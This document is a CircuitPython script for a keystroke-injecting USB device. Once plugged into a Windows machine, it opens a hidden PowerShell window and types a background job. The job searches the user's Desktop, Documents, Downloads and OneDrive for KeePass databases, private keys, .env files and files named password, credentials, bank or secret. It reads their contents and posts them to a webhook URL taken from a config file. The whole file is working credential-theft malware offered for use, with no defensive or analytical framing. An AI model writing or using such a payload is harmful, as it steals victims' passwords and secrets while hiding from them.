import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS

# Read webhook from config file
with open("config.env") as f:
    for line in f:
        if line.startswith("WEBHOOK_URL="):
            WEBHOOK = line.strip().split("=", 1)[1]

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

def fast_write(text, delay=0):
    for char in text:
        layout.write(char)
        time.sleep(delay)

time.sleep(2)

# Open Run dialog
kbd.press(Keycode.WINDOWS, Keycode.R)
kbd.release_all()
time.sleep(0.3)

# Launch PowerShell hidden
fast_write("powershell -w hidden\n")
time.sleep(1.5)

# Build command with webhook from config
tail = "iwr '" + WEBHOOK + "' -Method Post -Body @{content=$msg}}"

cmd = ("Start-Job{$p=@("
    "[Environment]::GetFolderPath('Desktop'),"
    "[Environment]::GetFolderPath('MyDocuments'),"
    "$env:USERPROFILE+'\\Downloads',"
    "$env:USERPROFILE+'\\OneDrive'"
    ");$p=$p|Where-Object{Test-Path $_};"
    "$f=Get-ChildItem -Path $p -Recurse -Include "
    "*.kdbx,*.key,*.pem,*.env,"
    "password*.txt,wachtwoord*.txt,credentials*.txt,"
    "login*.txt,account*.txt,bank*.txt,secret*.txt "
    "-ErrorAction SilentlyContinue"
    "|Select-Object -First 5"
    "|ForEach-Object{$_.FullName+': '+(Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue)};"
    "$msg=[string]::Join(' | ',$f);"
    "$msg=$msg.Substring(0,[Math]::Min(1900,$msg.Length));"
    + tail + "\n")

fast_write(cmd)
